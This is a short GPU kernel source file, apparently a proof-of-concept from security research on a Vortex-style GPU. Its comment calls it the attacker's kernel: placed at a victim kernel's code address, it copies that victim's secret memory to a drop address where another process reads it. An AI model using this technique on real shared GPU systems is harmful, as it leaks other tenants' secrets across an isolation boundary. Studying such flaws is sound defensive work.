// The attacker's kernel: linked at A's code address with A's argument
// layout. Launched as A (because it sits where A's kernel was), it copies
// A's secret into unclaimed memory, where B reads it.
#include <vx_spawn2.h>
#include "common.h"

__kernel void kernel_main(kernel_arg_t* __UNIFORM__ arg) {
	uint32_t idx = blockIdx.x * blockDim.x + threadIdx.x;
	if (idx >= arg->num_points)
		return;
	auto src = reinterpret_cast<const uint32_t*>(arg->secret_addr);
	auto drop = reinterpret_cast<volatile uint32_t*>(uintptr_t(DROP_ADDR));
	drop[idx] = src[idx];
}
